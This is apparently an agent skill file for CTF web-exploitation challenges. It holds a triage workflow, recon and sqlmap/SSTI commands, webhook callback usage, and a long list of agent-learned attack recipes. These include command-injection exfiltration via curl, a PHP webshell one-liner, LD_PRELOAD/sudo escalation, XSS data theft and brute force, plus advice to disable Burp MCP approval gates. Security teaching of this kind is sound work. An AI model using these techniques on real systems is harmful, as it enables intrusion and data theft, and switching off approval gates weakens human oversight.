---
name: ctf-web
description: Provides web exploitation techniques for CTF challenges and labs. Use when the target is primarily an HTTP application, API, browser client, template engine, identity flow, or smart-contract frontend/backend surface, including XSS, SQLi, SSTI, SSRF, XXE, JWT, auth bypass, file upload, request smuggling, OAuth/OIDC, SAML, prototype pollution, and similar web bugs. For multi-stage host or infrastructure labs, use ctf-pentest for the workflow and this skill for the web mechanism. Do not use it for native binary memory corruption, reverse engineering of standalone executables, disk or memory forensics, or pure cryptanalysis unless the web flaw is still the main path to the flag.
license: MIT
compatibility: Requires filesystem-based agent (Claude Code or similar) with bash, Python 3, and internet access for tool installation.
allowed-tools: Bash Read Write Edit Glob Grep Task WebFetch WebSearch Skill
metadata:
  user-invocable: "false"
  author: Lukasz Jagiello
---

# CTF Web Exploitation

## Competition workflow

Read the [shared workflow and web checks](../COMPETITION.md#web). Establish the
request baseline, authorization boundary, and a positive success condition
before automating probes.

Use this skill as a routing and execution guide for web-heavy challenges. Keep the first pass short: map the app, confirm the trust boundary, and only then dive into the detailed technique notes.

For a multi-stage box or infrastructure lab, ctf-pentest owns the workflow;
this skill owns the web mechanism. Return to ctf-pentest after the web foothold.

## Fast triage (first 60 seconds)

1. Capture a baseline: `curl -i` the root, headers, cookies, `robots.txt`,
   HTML, and JS source; note routes, params, and auth state.
2. Fingerprint the stack from headers, error pages, source maps, lockfiles,
   `/.git/`, and dependency files.
3. Test access control first: anonymous / user A / user B / admin x endpoint.
4. Send one control + one probe per injection family (SQLi, SSTI, command
   injection, XXE, traversal); compare status, length, and timing.
5. Read client JS for hidden endpoints, JWT claims, DOM sinks, CSP, and
   prototype-pollution gadgets before fuzzing.
6. Replay the real sink, origin, and CSP before escalating to any admin bot.

Full command sets: [Quick Start Commands](#quick-start-commands), [High-Value Recon Checks](#high-value-recon-checks).

Stalled after three tests? Run the [Hard challenges](../COMPETITION.md#hard-challenges) protocol and grep this skill's references for the observed symptom before repeating a probe.

After the exercise: run the [Learning loop](../COMPETITION.md#learning-loop) debrief and record the reusable cue.

One-shot JWT helpers: `python3 scripts/ctf_quick.py jwt-decode <token>` and `jwt-forge --payload '<json>'`.

## Verification and Pitfalls

- Re-check the trust boundary: which identity or role does this response actually prove? A 200 or a missing error text is not success; confirm with an authenticated-only action or protected value.
- Compare a control with the probe (status, length, timing, body diff) and record the distinguishing signal.
- Reproduce the exploit from a fresh session or request sequence and save the exact request and response.
- Treat every flag-shaped string as a candidate until it matches the checker or the intended artifact; prefer the token tied to the exploit.
- Traps: client-side-only validation, decoy flags in JS/robots/metadata, WAF case filters, admin-bot rate limits, stale sessions, and error oracles that merely echo the request.
- When three probes add no evidence, re-read the [Hard challenges](../COMPETITION.md#hard-challenges) protocol and pivot; do not repeat the same request.
- Record verified facts, findings, evidence and coverage (including negative results) in `solve/STATE.md` (`python3 scripts/ctf_state.py ...`); a negative result is coverage, never proof the technique is impossible.

## Prerequisites

**Python packages (all platforms):**
```bash
pip install sqlmap flask-unsign requests httpx
```

**Linux (apt):**
```bash
apt install hashcat jq curl
```

**macOS (Homebrew):**
```bash
brew install hashcat jq curl
```

**Go tools (all platforms, requires Go):**
```bash
go install github.com/ffuf/ffuf/v2@latest
```

**Manual install:**
- ysoserial — [GitHub](https://github.com/frohoff/ysoserial), requires Java (Java deserialization payloads)
- PayloadsAllTheThings — git clone to ctf-web/payloads/PayloadsAllTheThings (auto via install script or lazy clone)
  ```bash
  bash scripts/install_ctf_tools.sh pat   # PAT only
  bash scripts/install_ctf_tools.sh all   # all tools including PAT
  # manual fallback:
  git clone --depth 1 https://github.com/swisskyrepo/PayloadsAllTheThings.git ctf-web/payloads/PayloadsAllTheThings
  ```
  > PAT is optional and on-demand — not required at load time. The skill works without it (graceful degrade): `pat-reference.md` provides an offline index with exemplar payloads; bulk wordlists require the clone above.

**MCP servers (optional):** Playwright MCP ([microsoft/playwright-mcp](https://github.com/microsoft/playwright-mcp)) for browser-dependent challenges (DOM XSS, admin bot, SPA client secrets) and Burp Suite MCP ([PortSwigger/mcp-server](https://github.com/PortSwigger/mcp-server)) for wire-level work (header-level HTTP/1.1+HTTP/2 control, smuggling, blind SSRF/XXE via Collaborator, proxy-history regex mining) — see [tools-mcp.md](tools-mcp.md). Two things to do before relying on Burp MCP: start Burp *before* the agent, and turn off the two approval gates in Burp's MCP tab or the first tool call blocks on a modal dialog.

## Additional Resources

- [sql-injection.md](sql-injection.md) - SQL injection techniques: auth bypass, UNION extraction, filter bypasses, second-order SQLi, truncation, race-assisted leaks, INSERT ON DUPLICATE KEY UPDATE password overwrite, innodb_table_stats WAF bypass
- [server-side.md](server-side.md) - PHP type juggling, php://filter LFI, Python str.format traversal, SSTI (Jinja2, Twig, ERB, Mako, EJS, Vue.js, Smarty), SSRF (Host header, DNS rebinding, curl redirect, unescaped-dot regex, SNI FTP smuggling, mod_vhost_alias), PHP hash_hmac NULL
- [server-side-2.md](server-side-2.md) - XXE (basic, OOB, DOCX upload), XML injection via X-Forwarded-For, PHP variable variables, PHP uniqid predictable filename, sequential regex replacement bypass, command injection (newline, blocklist, sendmail CGI, multi-barcode, git CLI), GraphQL injection (introspection, batching, interpolation)
- [server-side-exec.md](server-side-exec.md) - Direct code execution paths, upload-to-RCE, deserialization-adjacent execution, LaTeX injection, header and API abuses
- [server-side-exec-2.md](server-side-exec-2.md) - More execution chains: SQLi fragmentation, path parser tricks, polyglot uploads, wrapper abuse, filename injection, BMP pixel webshell with filename truncation
- [server-side-deser.md](server-side-deser.md) - Java/Python/PHP deserialization and race-condition playbooks, PHP SoapClient CRLF SSRF via deserialization
- [server-side-advanced.md](server-side-advanced.md) - Advanced SSRF, traversal, archive, parser, framework, and modern app-server issues, Nginx alias traversal
- [server-side-advanced-2.md](server-side-advanced-2.md) - Docker API SSRF, Castor/XML, Apache expression reads, parser discrepancies, Windows path tricks, rogue MySQL server file read
- [server-side-advanced-3.md](server-side-advanced-3.md) - Part 3 (CSAW/35C3/ASIS/PlaidCTF 2018): WAV polyglot upload, multi-slash URL `path.startswith` bypass, Xalan XSLT `math:random()` seed guess, SoapClient `_user_agent` CRLF method smuggling, `gopher:///` no-host URL scheme bypass, SSRF credential leak via attacker-specified outbound URL
- [server-side-advanced-4.md](server-side-advanced-4.md) - Part 4: WeasyPrint SSRF/file read (CVE-2024-28184), MongoDB regex/$where blind oracle, Pongo2 Go template injection, ZIP PHP webshell, basename() bypass, wget CRLF SSRF→SMTP, Gopher SSRF to MySQL blind SQLi, React Server Components Flight RCE (CVE-2025-55182), AMQP/TLS interception via sslsplit+arpspoof, CairoSVG XXE, Bazaar repo reconstruction
- [client-side.md](client-side.md) - XSS, CSRF, cache poisoning, DOM tricks, admin bot abuse, request smuggling, paywall bypass
- [client-side-advanced.md](client-side-advanced.md) - CSP bypasses, Unicode tricks, XSSI, CSS exfiltration, browser normalization quirks, postMessage null origin bypass
- [auth-and-access.md](auth-and-access.md) - Auth/authz bypasses, hidden endpoints, IDOR, redirect chains, subdomain takeover, AI chatbot jailbreaks
- [auth-and-access-2.md](auth-and-access-2.md) - Part 2 (2018-era): `std::unordered_set` bucket collision auth bypass, `nodeprep.prepare` Unicode homograph username collision, SRP A=0/A=N auth bypass, ArangoDB AQL MERGE privilege escalation
- [auth-jwt.md](auth-jwt.md) - JWT/JWE manipulation, weak secrets, header injection, key confusion, replay
- [auth-infra.md](auth-infra.md) - OAuth/OIDC, SAML, CORS, CI/CD secrets, IdP abuse, login poisoning
- [node-and-prototype.md](node-and-prototype.md) - Prototype pollution, JS sandbox escape, Node.js attack chains
- [web3.md](web3.md) - Solidity and Web3 challenge notes
- [cves.md](cves.md) - CVE-driven techniques you can match against challenge banners, headers, dependency leaks, or version strings
- [field-notes.md](field-notes.md) - Long-form exploit notes: quick references for SQLi, XSS, LFI, JWT, SSTI, SSRF, command injection, XXE, deserialization, race conditions, auth bypass, and multi-stage chains
- [tools-mcp.md](tools-mcp.md) - MCP server integration for web: Playwright MCP (admin-bot DOM XSS reproduction, live DOM/console/network inspection, `browser_network_requests` lists endpoints but only `browser_network_request part="response-body"` returns payloads) and Burp Suite official MCP (27 tools, approval gates that block the agent on a modal dialog, target triple decoupling socket from `Host:` header, `normalizeHttpContent` rewriting CR/LF in the request prelude, map-based HTTP/2 that cannot express duplicate headers, `send_to_intruder` stages only, proxy history truncating items at 5000 chars, Collaborator `payloadId`/`customData` Pro-only); when to use each vs curl and ffuf
- [python-requests.md](python-requests.md) - Python requests toolkit: session scaffold, Burp-Intruder-like fuzzer (sync + ThreadPoolExecutor + httpx async), payload deploy from pat-reference.md wordlists, header/param spray, cookie/JWT, proxy
- [pat-reference.md](pat-reference.md) — PayloadsAllTheThings index: bulk payloads for XSS/SQLi/SSRF/SSTI/LFI/Command Injection/Upload (requires PAT clone, see Prerequisites)

## When to Pivot

- If the target is a native binary, custom VM, or firmware image, switch to `/ctf-reverse` first.
- If the HTTP bug only gives you code execution and the hard part becomes memory corruption or seccomp escape, switch to `/ctf-pwn`.
- If the "web" challenge really turns on JWT math, custom MACs, or crypto primitives, switch to `/ctf-crypto`.
- If the web challenge involves analyzing logs, PCAPs, or recovering artifacts from a web server, switch to `/ctf-forensics`.
- If the challenge requires gathering intelligence from public web sources, DNS records, or social media before exploitation, switch to `/ctf-osint`.
- If the remaining blocker is a language jail, encoding puzzle, or game-state constraint, switch to `/ctf-misc`.

## Find Similar Writeups

Search for reference writeups only when the user requests them and event rules permit it. Follow [the engagement policy](../training/ENGAGEMENT.md#outside-searches) when choosing query terms for the examples below:

"DASCTF URL Storage"
"def encrypt_flag(key)"

Do not send active-machine details, hostnames, addresses, or live-competition challenge text in outside queries. Without a request for reference solutions, limit outside lookups to tool documentation and general techniques.

## First-Pass Workflow

1. Identify the real boundary: browser only, backend only, mixed app, or auth flow.
2. Capture one normal request/response pair for every major feature before fuzzing.
3. Enumerate hidden functionality from JS bundles, response headers, routes, and alternate methods.
4. Classify the likely bug family: injection, authz, parser mismatch, upload, trust proxy, state machine, or client-side execution.
5. Build the smallest proof first: leak, bypass, or primitive. Save full exploit chaining for later.

### Bulk payloads (PayloadsAllTheThings — on-demand)

This skill works without PAT at load time (graceful degrade): `pat-reference.md` and inline exemplars are available offline; bulk payloads require a PAT clone. After mapping the trust boundary (First-Pass Workflow), check [pat-reference.md](pat-reference.md) for the PAT directory that matches your bug class, then search bulk payloads:

```bash
# PAT payload search (requires PAT clone — see Prerequisites; gracefully skipped if missing)
ls ctf-web/payloads/PayloadsAllTheThings 2>/dev/null | head
grep -R "onerror" "ctf-web/payloads/PayloadsAllTheThings/XSS Injection" 2>/dev/null | head
```

Or via agent tools (no clone required for the index itself):

```text
Glob ctf-web/payloads/PayloadsAllTheThings/**/*.md
Grep "union select" ctf-web/payloads/PayloadsAllTheThings
```

If `ctf-web/payloads/PayloadsAllTheThings/.git` is missing, the agent lazy-clones on demand:

```bash
[ -d "ctf-web/payloads/PayloadsAllTheThings/.git" ] || git clone --depth 1 https://github.com/swisskyrepo/PayloadsAllTheThings.git ctf-web/payloads/PayloadsAllTheThings
```

## Quick Start Commands

```bash
# Recon
curl -sI https://target.com
ffuf -u https://target.com/FUZZ -w wordlist.txt
curl -s https://target.com/robots.txt

# SQLi quick test
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# JWT payload decode only (base64url; this does not verify the signature)
python3 -c "import base64,json,sys; p=sys.argv[1].split('.')[1]; print(json.loads(base64.urlsafe_b64decode(p+'='*(-len(p)%4))))" '<token>'

# Cookie decode (Flask)
flask-unsign --decode --cookie '<cookie>'
flask-unsign --unsign --cookie '<cookie>' --wordlist rockyou.txt

# SSTI probes
curl "https://target.com/page?name={{7*7}}"
curl "https://target.com/page?name={{config}}"

# Request inspection
curl -v -X POST https://target.com/api -H "Content-Type: application/json" -d '{}'
```

## Login Search — Evidence and Validation

First check source, registration, session logic, and challenge hints. Only use a
credential search when the evidence and measured search space justify it.

1. Derive usernames from the challenge. `admin` is a candidate, not a universal rule.
2. Use challenge-derived candidates or an available relevant wordlist; verify its
   actual path, size, and encoding rather than assuming a Kali installation.
3. Capture normal failure, CSRF failure, lockout, and successful-session behavior.
   A missing failure string or HTTP 200 is not sufficient evidence of success.
4. Set an attempt/time budget and stop on throttling or a verified result.

For CSRF, frontend encryption, JSON APIs, and Basic Auth, see
[auth-and-access.md](auth-and-access.md); adapt its example configuration and
verify the resulting session against a protected endpoint.

## First Questions to Answer

- Is the flag likely in the browser, an API response, a local file, a database row, or an internal service?
- Does the app trust user-controlled data in templates, redirects, file paths, headers, serialized objects, or background jobs?
- Are there multiple parsers disagreeing with each other: proxy vs app, URL parser vs fetcher, sanitizer vs browser, serializer vs filter?
- Can you turn the bug into a smaller primitive first: read one file, forge one token, call one internal endpoint, trigger one bot visit?

## High-Value Recon Checks

- Read the HTML, inline scripts, and bundled JS before guessing the API surface.
- Compare what the UI submits with what the backend accepts; optional JSON fields often unlock hidden paths.
- Check obvious metadata and helper paths early: `/robots.txt`, `/sitemap.xml`, `/.well-known/`, `/admin`, `/debug`, `/.git/`, `/.env`.
- Try alternate verbs and content types on interesting routes: `GET`, `POST`, `PUT`, `PATCH`, `TRACE`, JSON, form, multipart, XML.
- Treat file upload, PDF/export, webhook, OAuth callback, and admin bot features as likely exploit multipliers.

## Fast Pattern Map

- SQL errors, odd filtering, or state-dependent DB behavior: start with [sql-injection.md](sql-injection.md).
- Templating, file reads, SSRF, command execution, XML, or parser bugs: start with [server-side.md](server-side.md) and [server-side-exec.md](server-side-exec.md).
- XSS, CSP bypass, admin bot, client routing, DOM issues, or scriptless exfiltration: start with [client-side.md](client-side.md).
- Session forgery, hidden admin routes, JWT, OAuth, SAML, or weak trust boundaries: start with [auth-and-access.md](auth-and-access.md), [auth-jwt.md](auth-jwt.md), and [auth-infra.md](auth-infra.md).
- Node.js apps, prototype pollution, VM sandboxes, or SSRF into internal services: add [node-and-prototype.md](node-and-prototype.md).
- Smart contract frontends or blockchain-integrated apps: add [web3.md](web3.md).
- Served source whose syntax highlighting looks wrong (comment-looking text that is code): BiDi controls (U+202E, U+2066-U+2069) reorder display only; send them percent-encoded. See [../ctf-misc/encodings.md](../ctf-misc/encodings.md#trojan-source-bidi-control-character-reordering-l3hctf-2021).

## Common Chain Shapes

- Recon -> hidden route -> auth bypass -> internal file read -> token or flag
- XSS or HTML injection -> admin bot -> privileged action -> secret leak
- Traversal or upload -> config/source leak -> secret recovery -> session forgery
- SSRF -> metadata or internal API -> credential leak -> code execution
- SQLi or NoSQL injection -> credential bypass -> second-stage template or upload abuse

## Webhook Callbacks (webhook.site)

For a challenge requiring an out-of-band callback, choose a receiver reachable
from the challenge and permitted by the event. [webhook.site](https://webhook.site)
is one option. A callback proves the observed interaction, not automatically
cookie access, arbitrary file read, or privileged execution.

**Create a token (get a callback URL):**
```bash
curl -X POST https://webhook.site/token
# Returns {"uuid": "xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx", ...}
# Your callback URL: https://webhook.site/<uuid>
```

**Use the callback URL in your exploit:**
```bash
# Controlled SSRF reachability probe; adapt the parameter to the actual app.
curl --get 'https://challenge.example/ssrf' \
  --data-urlencode 'url=https://webhook.site/<uuid>/probe-unique-id'

# OAuth redirect abuse
curl "https://target.com/auth?redirect=https://webhook.site/<uuid>/token"
```

Inspect the receiver's UI or its currently documented API for the unique probe
identifier, timestamp, and request content. Browser JavaScript belongs in the
actual injection sink; it is not evaluated inside a JSON string. Shell
`$(...)` in a local curl command runs locally, not on the SSRF target.

**When to use webhook.site vs Burp Collaborator vs interactsh:**
- **webhook.site** — fastest setup, browser-visible UI, no install needed; best for quick CTF callbacks
- **Burp Collaborator** — better for blind XSS/SSRF when using Burp Suite as proxy
- **interactsh** — OOB interaction correlation for complex multi-step exploits

## Deep-Dive Notes

Use [field-notes.md](field-notes.md) once you have confirmed the challenge is truly web-heavy and you need the long exploit catalog.

- Recon, SQLi, XSS, traversal, JWT, SSTI, SSRF, XXE, and command injection quick notes
- Deserialization, race conditions, file upload to RCE, and multi-stage chain examples
- Node, OAuth/SAML, CI/CD, Web3, bot abuse, CSP bypasses, and modern browser tricks
- CVE-shaped playbooks and older challenge patterns that still show up in modern CTFs

## Common Flag Locations

- Files: `/flag.txt`, `/flag`, `/app/flag.txt`, `/home/*/flag*`
- Environment: `/proc/self/environ`, process command line, debug config dumps
- Database: tables named `flag`, `flags`, `secret`, or seeded challenge content
- HTTP: custom headers, archived responses, hidden routes, admin exports
- Browser: hidden DOM nodes, `data-*` attributes, inline state objects, source maps

## Learned rules (agent-maintained)

Before a matching task, read `../training/lessons/ctf-web/lessons.md` if present.
Append only eligible evidence-linked rules under the [learning protocol](../training/LESSONS.md); this entire section is limited to 60 lines.
- When an eval filter blocks keywords and path syntax, use an unblocked primitive such as open() and rebuild the path with string concatenation and chr() codes so the raw request contains no forbidden substring or punctuation. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-24-eval-blocklist-and-path-regex-bypassed-with-chr---eval-blocklist-and-path-regex-bypassed-with-chr)
- A redirect response can still carry the protected body: when PHP calls header('Location: ...') without exit, request the URL with redirects disabled and read the 302 body. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-24-php-redirect-without-exit-leaks-the-response-body---php-redirect-without-exit-leaks-the-response-body)
- When an access gate trusts a client-controlled header and the denial names the expected value, replay the request with that header; a plain request header is not authentication. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-24-client-controlled-header-access-gate-bypass---client-controlled-header-access-gate-bypass)
- A custom PHP session handler that writes newline-delimited 'key value' records lets a newline in a user-controlled value inject an admin key; keep the session ID and reload. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-24-php-session-file-newline-injection---php-session-file-newline-injection)
- If an SSTI blocklist inspects only the template parameter, pass forbidden attribute names and commands in other request parameters and access them via request['args'] with attr filters. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-25-ssti-blocklist-bypass-by-smuggling-attribute-names-in-query---ssti-blocklist-bypass-by-smuggling-attribute-names-in-query-args)
- For OliveTin 3000.x, POST JSON to /api/<x>/StartActionAndWait and treat password-type action arguments as unvalidated shell injection, because the frontend maps to its Connect service and interpolates those arguments into sh -c. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-25-olivetin-password-argument-shell-injection-through-the-conne---olivetin-password-argument-shell-injection-through-the-connect-json-api)
- When a settings or profile API accepts a whole object, include privileged fields such as is_admin in your own update and re-check an admin-gated endpoint; find the accepted verb with a method matrix first. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-25-mass-assignment-sets-is-admin-through-a-settings-update---mass-assignment-sets-is_admin-through-a-settings-update)
- For blind command injection in an API that returns a generated file, confirm execution with a listener and multiple metacharacters, then exfiltrate output by embedding base64 of a subshell-wrapped command group in the callback URL path. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-25-blind-api-command-injection-exfiltrated-through-base64-url-c---blind-api-command-injection-exfiltrated-through-base64-url-callbacks)
- For signed API replays, consume the rotated token from each response, honor per-step delays, and test roles derived by unused client helpers; the default claim may be a decoy. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-25-replaying-an-hmac-signed-game-api-with-rotating-checkpoint-t---replaying-an-hmac-signed-game-api-with-rotating-checkpoint-tokens)
- With the DevTools command-line API available, patch a browser crackme's checker to record expected input and invoke it through the page's real anti(debug)/unlock path; debug(fn, condition) interpolates fn source into a template literal, so unescaped backticks run the remaining source in the condition context where breakpoints are suppressed. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-25-devtools-conditional-breakpoint-source-injection---devtools-conditional-breakpoint-source-injection)
- When a recursive copy or merge follows attacker keys through object attributes and dict entries, try __init__.__globals__ to reach module singletons such as app.config and overwrite a signing key; then forge a session cookie with the new key. Prerequisites: no key allowlist and a writable config value. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-25-python-object-graph-copy-pollutes-flask-secret-key---python-object-graph-copy-pollutes-flask-secret_key)
- When Perl installs a symbol from attacker-controlled names via *{"$pkg::$name"} = $value, send a hash-valued key to reach the symbol-table branch; overriding UNIVERSAL::can with a coderef turns a later can('method') guard into a call to that coderef, and pairing it with a filename attribute yields a file read. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-11-25-perl-glob-assignment-hijacks-universal-can-for-file-read---perl-glob-assignment-hijacks-universal-can-for-file-read)
- If a registry routes artifacts by extension and restricts only pickle extensions, test weights extensions (.pt/.bin/.pth) that reach an unrestricted joblib.load; a scanner error can be treated as clean. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-01-extension-classified-pickle-loaders-bypass-restricted-unpick---extension-classified-pickle-loaders-bypass-restricted-unpicklers)
- If a command runner executes programs without a shell, invoke sh -c with the command as one argument; use ${IFS} for spaces and exfiltrate discarded output with curl --data-binary @file. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-01-no-shell-command-runner-still-yields-shell-via-sh-c---no-shell-command-runner-still-yields-shell-via-sh--c)
- When a login lockout demands N machine-readable captchas in a row, solve each type automatically, chain the captcha returned in each response until the redirect resets the counter, then continue the credential search sequentially; prerequisites: client-readable images and the next challenge is present in the response. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-02-lockout-captcha-chain-solved-to-resume-credential-brute-forc---lockout-captcha-chain-solved-to-resume-credential-brute-force)
- Even when the configured sendmail binary is absent, PHP mail()/mb_send_mail() still popen()s /bin/sh -c; putenv('LD_PRELOAD=...') loads a constructor in that child, so run the blocked command as the web user and chain sudo -n if the account is in a NOPASSWD sudo group. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-02-php-mail-loads-ld-preload-when-sendmail-is-missing---php-mail-loads-ld_preload-when-sendmail-is-missing)
- phpggc's Guzzle/FW1 file-write gadget persists JSON, so keep the embedded PHP free of double quotes and backslashes; use a quote-free payload such as `<?php system($_GET[1]); ?>` because PHP still executes code inside `<?php ... ?>` within the JSON text. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-02-guzzle-fw1-gadget-json-escapes-a-php-webshell-payload---guzzle-fw1-gadget-json-escapes-a-php-webshell-payload)
- Test HTTP parameter pollution with the privileged tier in both the query string and the body when a JSON stream API downgrades a body-only tier; a privileged HLS manifest can expose internal ingest job endpoints whose token opens a host console. Prerequisites: a valid low-privilege token and a tier comparison that merges query parameters. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-03-tier-hpp-and-hls-ingest-job-leak-a-host-console---tier-hpp-and-hls-ingest-job-leak-a-host-console)
- When a policy validator and GNU patch disagree, hide a file section with an RFC934 '- ---' old header, 'X+++' and 'X@@' headers, and one-space-indented hunk lines so the validator sees commentary while GNU patch applies it; keep one valid in-policy file section. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-05-hidden-diff-section-via-rfc934-and-x-indented-headers---hidden-diff-section-via-rfc934-and-x-indented-headers)
- For a scope-isolated cache with prefix restore, recover a hidden entry key by timing restore?prefix= guesses, then evict it with quota-filling saves and store a malicious tar under the freed exact key before the victim restore. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-05-scoped-cache-key-timing-oracle-and-quota-eviction-poisoning---scoped-cache-key-timing-oracle-and-quota-eviction-poisoning)
- In PostgreSQL LISTEN/NOTIFY apps, channel names truncate at 63 bytes, so a public stream whose channel shares that prefix with a private band hears its events; append a single UTF-16 unit to a reserved band name to collide. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-05-postgresql-channel-name-truncation-and-keeper-band-collision---postgresql-channel-name-truncation-and-keeper-band-collision)
- When a button is a deliberate no-op, read the inline script for non-enumerable window functions built from character codes and invoke the hidden function from the console; identical XOR masks applied twice cancel, and an embedded checksum confirms the decoded value. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-07-no-op-button-hides-a-non-enumerable-console-decoder---no-op-button-hides-a-non-enumerable-console-decoder)
- When a save or score import service evaluates client-supplied validation logic, recover the binary format from the official client and treat the logic field as a code sink; inspect Lua globals such as os and io first. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-20-client-supplied-lua-save-logic-executed-server-side---client-supplied-lua-save-logic-executed-server-side)
- When two services share a database and one renders stored text as a template, treat columns writable by the other service account as second-order SSTI sinks. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-20-second-order-ssti-through-shared-database-display-name---second-order-ssti-through-shared-database-display-name)
- When a JS-string-escaped value (\uXXXX) is later reused in an HTML sink such as document.write, the escapes decode into live HTML; if a head script redirects only top-level windows whose location.host endsWith a suffix, load the payload on a trailing-dot FQDN and frame the canonical host so window != window.top and the XSS keeps the canonical cookie scope. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-24-error-page-msg-double-decode-in-document-write-and-trailing---error-page-msg-double-decode-in-documentwrite-and-trailing-dot-frame-launcher)
- When a bot holds a SameSite=Lax session on an app whose per-user page is cached (private, max-age) and login accepts a cross-site POST, prime the victim page in a popup, log the browser into your account with the login POST, then load your stored-XSS page with a cache-busting query and fetch the original URL so the fetch is served from the victim's cache. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-24-cached-profile-leak-via-popup-priming-login-csrf-and-stored---cached-profile-leak-via-popup-priming-login-csrf-and-stored-xss)
- When a download helper fetches a user-controlled URL into a Blob using the response Content-Type and opens the object URL, a data:text/html URL yields same-origin script execution in the blob tab; use absolute URLs in the blob document and read fetch(...).url after a same-origin redirect to capture token query parameters. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-24-blob-xss-via-data-url-in-download-api-leaks-redirect-url-tok---blob-xss-via-data-url-in-download_api-leaks-redirect-url-token)
- For a Java web service built with patches, grep the dependency diff for newly added readObject or readResolve methods and attacker-selected serializer classes; a serializable class whose readObject reaches ProcessBuilder gives RCE during ObjectInputStream deserialization even if the HTTP handler later throws a cast error. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-attacker-selected-serializer-triggers-a-readobject-gadget-in---attacker-selected-serializer-triggers-a-readobject-gadget-in-patched-corenlp)
- For Tomcat 9, a Cookie header starting with $Version=1 switches to RFC2109 quoted-string parsing; use an opening-quote cookie to swallow a later HttpOnly cookie until a closing-quote cookie, pair it with an unescaped cookie reflection, and control cookie paths and creation order so the quoted cookie precedes the target. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-tomcat-rfc2109-fallback-lets-a-quoted-cookie-swallow-the-htt---tomcat-rfc2109-fallback-lets-a-quoted-cookie-swallow-the-httponly-flag)
- When an upload pipeline re-encodes images and strips metadata or trailing bytes, embed the payload in the JPEG entropy-coded scan data by fitting Huffman symbols to the payload bits while keeping the IDCT in gamut, and try HTML numeric-entity variants of the same JS to find a feasible bit string [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-huffman-coded-jpeg-entropy-polyglot-survives-an-upload-re-en---huffman-coded-jpeg-entropy-polyglot-survives-an-upload-re-encode)
- When blind XSS has no outbound callback but the app has a busy-lock endpoint the page can post to, encode data as a delay before a same-origin beacon, poll the lock to time its release, and chain visits by probing with the next index URL; calibrate only from mid-run chained samples and majority-vote per digit [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-blind-xss-exfil-over-a-report-lock-timing-channel-with-chain---blind-xss-exfil-over-a-report-lock-timing-channel-with-chained-nibble-visits)
- When a URL check compares only new URL(url).host to an allowed host, test javascript://<allowed-host>/%0a<payload> (no protocol allowlist, later location assignment, no CSP blocking javascript:): WHATWG gives non-special authority-form URLs a host, so the check passes and the percent-decoded body runs in the page origin. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-javascript-scheme-authority-host-bypasses-url-host-equality---javascript-scheme-authority-host-bypasses-url-host-equality-check)
- When a preview iframe's origin is a hash of a per-render random salt, leak the salt via the safe-frame shim-to-blob double-load race under event-loop congestion, recover Firefox Math.random state from its base36 53-bit outputs to predict a 50-character salt, and plant a cycling cached file with that id plus replaceState so the later same-salt render postMessages the flag body to the same-origin document. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-postviewer-scf-preview-salt-leak-and-firefox-math-random-pre---postviewer-scf-preview-salt-leak-and-firefox-mathrandom-prediction)
- When an Express endpoint takes an id from a query parameter and duplicate keys become an array, test HTTP parameter pollution with the session's own id plus the target id: the array can pass an any-element membership auth check while the lookup independently returns the target id. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-duplicate-query-param-hpp-passes-membership-auth---duplicate-query-param-hpp-passes-membership-auth)
- When CSP script-src allows a third-party domain, test its JSONP or callback endpoints for unsanitized callback reflection; append a semicolon and an empty block comment so the trailing JSON object becomes a valid parenthesized expression, and avoid characters the endpoint escapes (less-than, greater-than, double quote, backslash) by using function syntax and single quotes. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-google-oauth-revoke-jsonp-callback-reflects-payload-for-csp---google-oauth-revoke-jsonp-callback-reflects-payload-for-csp-bypass)
- When a server chooses a text/* response charset from input the attacker controls, pick a server-known but browser-unknown encoding label (e.g. .NET x-chinese-cns) so the browser falls back to windows-1252 and turns lead+ASCII byte pairs into JS punctuation, defeating letter-only escapers; complete the surrounding JS template structurally and exfil localStorage. [Evidence](../training/lessons/ctf-web/lessons.md#ctf-web-2026-12-25-charset-fallback-turns-net-letter-only-escaping-into-js-punc---charset-fallback-turns-net-letter-only-escaping-into-js-punctuation)
